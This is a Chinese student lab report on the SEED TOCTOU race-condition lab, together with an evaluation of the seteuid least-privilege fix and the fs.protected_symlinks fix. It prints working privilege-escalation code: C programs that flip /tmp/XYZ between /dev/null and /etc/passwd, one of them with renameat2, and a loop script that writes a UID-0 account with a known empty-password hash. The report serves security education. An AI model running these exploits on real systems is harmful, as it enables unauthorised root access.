![](data:image/x-emf;base64...)

课程实践报告

![](data:image/png;base64...)

**课程<u>网络攻防技术(314006040)</u>**

**课序号<u>2</u>**

**作业名称实验-竞态条件漏洞实验**

**评分**

**姓名**<u>（已隐去）</u>**学号**<u>（已隐去）</u>

**评阅意见**

# 作业题目

本实验以SEED竞态条件漏洞实验为内容，要求利用一个setuidroot程序中的TOCTOU（检查与使用）竞态条件漏洞获取root权限，并对两种防护机制进行评估。具体任务如下：

（1）任务1选择目标：以超级用户身份向/etc/passwd末尾手动添加记录test:U6aMy0wojraho:0:0:test:/root:/bin/bash，验证是否无需输入口令即可登录test帐户、登录后是否具有root权限；验证完成后删除该记录。

（2）任务2.A模拟慢速机器：在漏洞程序的access()与fopen()之间插入sleep(10)，在10秒时间窗口内通过符号链接使/tmp/XYZ指向/etc/passwd，演示如何让程序替我们写入具有root权限的帐户记录。

（3）任务2.B真正的攻击：编写攻击程序（先unlink()再symlink()）和自动监控脚本，反复运行漏洞程序直至攻击成功；分析/tmp/XYZ所有者变为root导致攻击失败的现象，并使用renameat2(RENAME\_EXCHANGE)的原子交换策略改进攻击程序。

（4）防护措施一最小权限原则：使用seteuid()暂时禁用root权限修复漏洞程序，再次发动攻击，记录观察结果并给出解释。

（5）防护措施二Ubuntu内置方案：开启fs.protected\_symlinks=1后再次攻击，描述观察结果，并回答：此保护方案是如何工作的？它有何限制？

（6）提交要求：提交带截图的详细实验报告，说明所做的工作与观察到的现象，对有趣或令人惊讶的观察结果进行解释；列出重要的代码段并附上解释。

# 实验过程

**（一）漏洞原理：access()与fopen()之间的时间窗口**

存在漏洞的程序vulp.c是一个root所有的setuid程序：普通用户seed运行它时，真实用户ID仍为seed，有效用户ID则变为0，程序因此能够写入任何文件。为了避免误覆盖他人文件，程序先用access()检查真实用户对/tmp/XYZ的写权限，再以root身份用fopen()打开同一路径追加用户输入，关键代码如下：

scanf("%50s",buffer);
if(!access(fn,W\_OK)){/\*①以真实用户ID检查\*/
fp=fopen(fn,"a+");/\*②以root有效用户ID打开\*/
...

access()用真实用户ID做判断，fopen()用有效用户ID做实际操作，两个调用都以字符串/tmp/XYZ解析路径，但解析发生在不同时刻。如果攻击者能在两次调用之间把/tmp/XYZ换成指向/etc/passwd的符号链接，access()检查的其实是/dev/null（seed可写，检查通过），fopen()打开的却是/etc/passwd，而且是以root身份打开，于是用户的输入被追加进密码文件。这就是典型的TOCTOU（Time-of-ChecktoTime-of-Use）竞态条件。它的危险不只来自时间窗口，更来自窗口内那把本不需要的root特权。

**（二）任务1：目标选择与魔法口令**

/etc/passwd每行由七个冒号分隔的字段组成，第三个字段是用户ID。root之所以是root，是因为它的UID为0，与用户名无关；因此只要向该文件加入一条UID为0的记录，就创建了一个root权限帐户。密码字段通常写x，表示哈希存放在/etc/shadow中；如果把哈希直接写进第二个字段，系统就不再查询shadow，可以省去同时修改shadow的麻烦。U6aMy0wojraho是UbuntuLiveCD中预留的空口令魔法值（第6位是数字0而非字母O），把它放入密码字段后，sutest无需输入口令即可登录。手动添加该记录并验证，既确认了攻击目标可行，也证明后续攻击只要写入同样一行就能取得root权限。

**（三）任务2.A：利用放大后的时间窗口**

为了看清窗口，先在access()与fopen()之间插入sleep(10)。运行vulp之前让/tmp/XYZ指向/dev/null，access()以seed身份检查会通过；趁程序睡眠的10秒用ln-sf/etc/passwd/tmp/XYZ把链接改指密码文件；sleep结束后fopen()以root身份打开/etc/passwd并追加输入，攻击成功。值得注意的是，我们自始至终都没有修改文件名/tmp/XYZ，改变的只是这个名称在当前时刻所指的对象——符号链接正是让“同名不同物”成立的关键。10秒窗口把这一过程放大到肉眼可见，但它只是模拟，真实程序中的窗口只有微秒级。

**（四）任务2.B：真实竞态攻击**

删除sleep()后，单次命中概率极低，必须让攻击程序与目标程序并行运行并反复尝试。攻击程序不断unlink()旧链接、symlink()新链接；但链接不能始终指向/etc/passwd：access()以真实用户seed检查，指向/etc/passwd时必然失败并打印Nopermission。因此必须让链接在两个目标之间来回切换——指向/dev/null时让access()通过，指向/etc/passwd时让fopen()得手，把命中交给概率。基础版攻击程序如下：

#include<unistd.h>

intmain()
{
while(1){
unlink("/tmp/XYZ");symlink("/dev/null","/tmp/XYZ");
usleep(100);
unlink("/tmp/XYZ");symlink("/etc/passwd","/tmp/XYZ");
usleep(100);
}
return0;
}

监控脚本循环运行vulp，每次比较ls-l/etc/passwd的输出；一旦密码文件被修改就停止循环并输出STOP信息。脚本内容如下：

#!/bin/bash
CHECK\_FILE="ls-l/etc/passwd"
old=$($CHECK\_FILE)
new=$($CHECK\_FILE)
while["$old"=="$new"]
do
echo"test:U6aMy0wojraho:0:0:test:/root:/bin/bash"|./vulp
new=$($CHECK\_FILE)
done
echo"STOP...Thepasswdfilehasbeenchanged"

运行期间终端不断出现Nopermission属正常现象，表示该轮access()恰好看到的是/etc/passwd；出现STOP...Thepasswdfilehasbeenchanged，说明某一次access()与fopen()之间恰好完成了链接切换，攻击命中。这种攻击没有“必然成功”的路径，只有不断提高尝试次数、等待概率兑现。

**（五）攻击程序自身的竞态与原子交换改进**

第一次攻击成功后可以注意到一个隐患：unlink()与symlink()是两个独立的系统调用，它们之间也存在时间窗口。若vulp恰好在此窗口内执行fopen(fn,"a+")，此时文件已被删除，它会以root身份新建一个root所有的/tmp/XYZ；而/tmp带黏滞位，seed无权删除他人拥有的文件，攻击程序从此再也无法操作该路径，攻击永久失败。也就是说，攻击者被目标程序的竞态条件“反杀”了：我们在攻击一个有竞态漏洞的程序，自己的攻击程序却存在同样的竞态。

解决办法是让替换链接的操作变成原子的。Linux的renameat2()提供RENAME\_EXCHANGE标志，可以在一次系统调用中交换两个路径，不存在中间状态。改进后的攻击程序只在开始时建立/tmp/XYZ（→/dev/null）与/tmp/ABC（→/etc/passwd）两条链接，循环中只做一次原子交换，代码如下：

#define\_GNU\_SOURCE
#include<stdio.h>
#include<unistd.h>

intmain()
{
unsignedintflags=RENAME\_EXCHANGE;

/\*两条符号链接只在开始时建立一次\*/
unlink("/tmp/XYZ");symlink("/dev/null","/tmp/XYZ");
unlink("/tmp/ABC");symlink("/etc/passwd","/tmp/ABC");

/\*循环内只做原子交换\*/
while(1){
renameat2(0,"/tmp/XYZ",0,"/tmp/ABC",flags);
usleep(100);
}
return0;
}

交换之后两条链接的指向互换，下一次交换又会换回来，因此无需反复删除和重建。/tmp/XYZ的指向只会整体地在/dev/null与/etc/passwd之间切换，目标程序没有任何机会在“链接不存在”的瞬间创建root所有的文件，攻击程序自身的竞态条件被彻底消除。

**（六）防护一：最小权限原则**

漏洞的根源不是access()检查得不够严，而是程序在不需要root的时候仍然带着root特权。正确的修复是应用最小权限原则：进入main()后立即用seteuid(getuid())把有效用户ID降为真实用户ID，让access()与fopen()在同一个普通用户身份下工作；同时检查fopen()的返回值，避免失败后对空指针写入。修复后的关键代码如下：

uid\_teuid;

euid=geteuid();/\*保存有效uid(root)\*/
seteuid(getuid());/\*暂时放弃root权限\*/

scanf("%50s",buffer);

if(!access(fn,W\_OK)){
fp=fopen(fn,"a+");
if(fp==NULL){/\*打不开=真实用户确实无权写该文件\*/
perror("fopen");
return1;
}
fwrite("\n",sizeof(char),1,fp);
fwrite(buffer,sizeof(char),strlen(buffer),fp);
fclose(fp);
}
elseprintf("Nopermission\n");

修复后，即使攻击者仍然能在检查与使用之间切换链接，fopen()也只是一个普通用户去打开/etc/passwd，内核会直接拒绝并返回NULL，程序打印错误而不写入任何内容。窗口依然存在，但窗口内已没有可利用的特权，攻击失败；而对用户本来就有权写的文件，程序仍能正常工作，功能不受影响。这正说明防护竞态条件的正确思路：与其试图把窗口关死，不如让窗口内没有可被滥用的权力。

**（七）防护二：Ubuntu内置的符号链接保护**

开启fs.protected\_symlinks=1后，内核对“全局可写+黏滞位”目录（如/tmp）中的符号链接增加了跟随限制：只有当链接的所有者与跟随进程的文件系统uid相同，或链接所有者与目录所有者相同时，才允许跟随。本实验中链接由seed创建（所有者seed），跟随者是有效uid为0的vulp，而/tmp的所有者是root；两个条件都不满足，内核在fopen()跟随链接时返回EACCES。至于access()，内核把它视为“以真实uid提出的询问”，此时跟随者（seed）与链接所有者（seed）一致，允许跟随，但随后对/etc/passwd的写权限检查仍以真实用户身份进行，结果是不通过，打印Nopermission。两种失败叠加，攻击无法成功。

这一保护的限制也很明显。第一，它只保护黏滞位且全局可写的目录中的符号链接，普通目录、非黏滞目录中的链接以及硬链接都不在保护范围内。第二，如果攻击者自己拥有目录，链接所有者与目录所有者相同，跟随会被允许，保护完全失效，因此它不能替代最小权限原则。第三，它只阻断“借特权跟随他人创建的链接”这一种场景，并没有消除access()与fopen()之间的TOCTOU窗口本身，其他形式的竞态条件仍可能存在。它是一项纵深防御措施，而不是根治方案。

# 实验环境与网络拓扑

硬件与虚拟化平台：实验在Windows主机上的VMwareWorkstation虚拟机中完成，客户机为SEEDUbuntu20.04（x86\_64），分配2个虚拟CPU和8GB内存，网络采用NAT模式。

软件环境：Ubuntu20.04LTS自带gcc（9.x）、bash与nano；实验以普通用户seed（口令dees）登录，需要root权限的命令通过sudo执行；实验源码与可执行程序统一放在~/racecond目录中。

防护机制初始状态：实验开始前执行sudosysctl-wfs.protected\_symlinks=0与sudosysctl-wfs.protected\_regular=0，关闭Ubuntu内置的符号链接保护和/tmp普通文件保护；任务6.2再开启fs.protected\_symlinks=1进行对照，实验结束后恢复默认值。

网络拓扑：本实验是单机本地提权实验，攻击者（seed进程）与目标特权程序（vulp）运行在同一台虚拟机上，二者通过/tmp目录中的文件名/tmp/XYZ发生关联，不涉及网络通信，因此没有额外的网络拓扑。

# 实验步骤

**（一）环境准备：关闭防护机制**

进入工作目录后，先关闭两项内核防护并确认其取值。由于fs.protected\_\*键的读取同样受root权限限制，直接以seed身份执行sysctl会报permissiondenied，需要加sudo。确认结果两项均为0后，再编译漏洞程序。

![屏幕截图 2026-11-23 143957](data:image/png;base64...)

图1关闭fs.protected\_symlinks与fs.protected\_regular

![屏幕截图 2026-11-23 145702](data:image/png;base64...)

图2确认两项防护机制均已关闭（读取sysctl需使用sudo）

**（二）编译setuid漏洞程序**

按照讲义编写vulp.c（图3），编译后用chown把所有者改为root、chmod4755设置setuid位。图4中ls-l显示权限为-rwsr-xr-x、所有者为root，说明setuid位已生效；此后普通用户seed运行vulp时，其有效用户ID变为0，而真实用户ID仍为seed，漏洞的前提由此成立。

![屏幕截图 2026-11-23 145727](data:image/png;base64...)

图3存在竞态条件漏洞的vulp.c

![屏幕截图 2026-11-23 145841](data:image/png;base64...)

图4编译并设置setuid位后的vulp

**（三）任务1：验证魔法口令**

以root身份把test记录追加到/etc/passwd末尾（图5）。执行sutest，在Password:处直接按回车即可登录；whoami显示root，id显示uid=0(root)，证明魔法口令有效且该帐户拥有root权限（图6）。验证完成后删除该记录（图7），为任务2以普通用户身份实施攻击做准备。

![屏幕截图 2026-11-23 145913](data:image/png;base64...)

图5向/etc/passwd末尾追加test帐户记录

![屏幕截图 2026-11-23 150028](data:image/png;base64...)

图6免密登录test，id显示uid=0(root)

![屏幕截图 2026-11-23 150115](data:image/png;base64...)

图7删除test帐户记录

**（四）任务2.A：模拟慢速机器**

在access()与fopen()之间插入sleep(10)（图8），重新编译并重新设置setuid位（图9）。先让/tmp/XYZ指向/dev/null（图10），再以管道方式运行vulp；在程序暂停的10秒内用ln-sf/etc/passwd/tmp/XYZ切换链接（图11）。10秒后fopen()以root身份打开/etc/passwd，把test行写入其中。图12验证tail输出test行且sutest后uid=0；最后删除test行并清理链接（图13）。

![屏幕截图 2026-11-23 150342](data:image/png;base64...)

图8在access与fopen之间加入sleep(10)

![屏幕截图 2026-11-23 150415](data:image/png;base64...)

图9重新编译并恢复setuid位

![屏幕截图 2026-11-23 150440](data:image/png;base64...)

图10让/tmp/XYZ指向/dev/null

![屏幕截图 2026-11-23 150616](data:image/png;base64...)

图11在10秒窗口内把链接切换到/etc/passwd并运行vulp

![屏幕截图 2026-11-23 150759](data:image/png;base64...)

图12任务2.A攻击成功：密码文件中出现test行且可获取root权限

![屏幕截图 2026-11-23 150827](data:image/png;base64...)

图13任务2.A收尾：删除test行与/tmp/XYZ

**（五）任务2.B：基础版竞态攻击**

删除sleep(10)后重新编译，并用grep确认源码中已无sleep（图14）。攻击程序attack.c（图15）在/dev/null与/etc/passwd之间反复切换符号链接；监控脚本（图16）循环运行vulp并比较ls-l/etc/passwd的输出。先运行./attack，再运行./attack\_process.sh：终端先反复出现Nopermission，随后输出STOP...Thepasswdfilehasbeenchanged（图17），表示攻击命中；图18验证test帐户再次取得root权限。

![屏幕截图 2026-11-23 150909](data:image/png;base64...)

图14删除sleep后重新编译，确认源码已无sleep

![屏幕截图 2026-11-23 150942](data:image/png;base64...)

图15基础版攻击程序attack.c（在/dev/null与/etc/passwd之间切换）

![屏幕截图 2026-11-23 151050](data:image/png;base64...)

图16循环运行vulp并监控/etc/passwd的脚本

![屏幕截图 2026-11-23 151258](data:image/png;base64...)

图17基础版攻击成功，脚本输出STOP信息

![屏幕截图 2026-11-23 151325](data:image/png;base64...)

图18验证攻击创建的test帐户拥有root权限

**（六）任务2.B改进：renameat2原子交换**

清理上一次写入的test行以及/tmp/XYZ、/tmp/ABC（图19）；改进版attack2.c（图20）只在开始时建立两条链接，循环内用renameat2(RENAME\_EXCHANGE)原子交换它们的指向，避免unlink()+symlink()两步之间被vulp抢占而生成root所有的/tmp/XYZ。再次运行监控脚本，很快输出STOP（图21），图22验证test帐户的root权限。

![屏幕截图 2026-11-23 151425](data:image/png;base64...)

图19改进攻击前的清理：删除test行与/tmp/XYZ、/tmp/ABC

![屏幕截图 2026-11-23 151449](data:image/png;base64...)

图20使用renameat2(RENAME\_EXCHANGE)的原子交换攻击程序

![屏幕截图 2026-11-23 151546](data:image/png;base64...)

图21原子交换攻击成功，脚本输出STOP信息

![屏幕截图 2026-11-23 151616](data:image/png;base64...)

图22验证原子交换攻击创建的test帐户可获取root权限

**（七）防护一：最小权限原则修复后再次攻击**

编写修复版vulp\_fixed.c（图23）：进入main()后保存有效uid并调用seteuid(getuid())放弃root权限，同时对fopen()的返回值进行检查。编译并重新设置setuid位（图24）。再次攻击前确认两项防护仍为0、删除test行并清理链接（图25）；此处直接读取sysctl仍提示permissiondenied，说明该键的读取同样需要sudo。攻击运行期间终端只出现Nopermission与fopen:Permissiondenied（图26），脚本始终不输出STOP，攻击失败。

![屏幕截图 2026-11-23 151724](data:image/png;base64...)

图23最小权限原则修复版vulp\_fixed.c

![屏幕截图 2026-11-23 151747](data:image/png;base64...)

图24编译修复版并设置setuid位

![屏幕截图 2026-11-23 151830](data:image/png;base64...)

图25确认防护状态并清理现场（直接读取sysctl被拒绝）

![屏幕截图 2026-11-23 152002](data:image/png;base64...)

图26修复版程序遭受攻击：只出现Nopermission与fopen:Permissiondenied

**（八）防护二：开启Ubuntu内置保护后再次攻击**

先恢复存在漏洞的vulp版本（图27），再开启fs.protected\_symlinks=1（图28）。重新运行攻击：终端交替出现Nopermission与Segmentationfault，脚本永不停止（图29）。原因是fopen()以root身份跟随seed所有的链接时被内核拒绝并返回NULL，而原程序没有检查返回值，fwrite()对空指针操作触发段错误。图30删除test行并恢复系统默认防护，实验结束。

![屏幕截图 2026-11-23 152035](data:image/png;base64...)

图27恢复存在漏洞的vulp版本

![屏幕截图 2026-11-23 152147](data:image/png;base64...)

图28重新开启fs.protected\_symlinks保护

![屏幕截图 2026-11-23 152242](data:image/png;base64...)

图29开启保护后攻击失败：Nopermission与Segmentationfault交替出现

![屏幕截图 2026-11-23 152329](data:image/png;base64...)

图30实验收尾：确认无test记录并恢复系统默认防护

**心得体会**

这次实验让我第一次亲手把一个“理论上的时间窗口”变成了root权限。以前对竞态条件的理解停留在“多线程不加锁会出错”，而vulp.c只有单进程、没有并发线程，漏洞却真实存在——问题出在access()与fopen()两次系统调用之间，文件名/tmp/XYZ的含义可以被第三方悄悄改变。这让我认识到TOCTOU的本质不只是“数据竞争”，更是“检查与使用之间对象身份的替换”。

攻击实现中最有意思的是链接的切换策略。我原以为让/tmp/XYZ一直指向/etc/passwd就够了，实际运行时终端却不断刷Nopermission：access()用真实用户seed做检查，链接指向/etc/passwd时永远没有写权限。必须在/dev/null与/etc/passwd之间来回切换，让检查落在/dev/null上、让打开落在/etc/passwd上。看到STOP...出现的那一刻，我对“概率攻击”和“时间窗口”有了具体的感受——成功不是必然，而是大量重复之后概率的兑现。

更让我意外的是攻击程序自己也有竞态条件：unlink()与symlink()不是原子的，目标程序可能在两步之间以root创建/tmp/XYZ，而/tmp的黏滞位让seed再也删不掉它，攻击从此永久失败。改用renameat2(RENAME\_EXCHANGE)原子交换两条链接之后问题消失。这个“攻击者的竞态被目标程序反杀”的插曲让我印象很深：无论是写安全代码还是写攻击代码，非原子操作都是共同的天敌。

两种防护的对比也很有启发。seteuid修复并没有“加强检查”，而是让程序干脆不带特权运行——检查和使用都以普通用户身份执行，窗口仍然存在，但窗口内已无特权可用，这是最小权限原则的威力。Ubuntu的protected\_symlinks则是在内核层拒绝root跟随/tmp中由他人创建的符号链接，开启后攻击确实失败；但它的保护范围仅限黏滞位且全局可写的目录，如果攻击者拥有目录，链接所有者与目录所有者相同，保护就会失效。它降低了风险，却不能替代正确的权限设计。

实验中的一些小问题也让我积累了经验：读取fs.protected\_\*这类sysctl键同样需要sudo，直接读取会报permissiondenied；每次重新编译vulp后都必须重新chownroot和chmod4755，否则setuid位丢失，攻击怎么都不会成功；动手前备份/etc/passwd、给虚拟机拍快照，才能在实验出错时从容恢复。整体上，这次实验把课堂上的TOCTOU、最小权限和符号链接保护串成了一条完整的攻防链条，收获很大。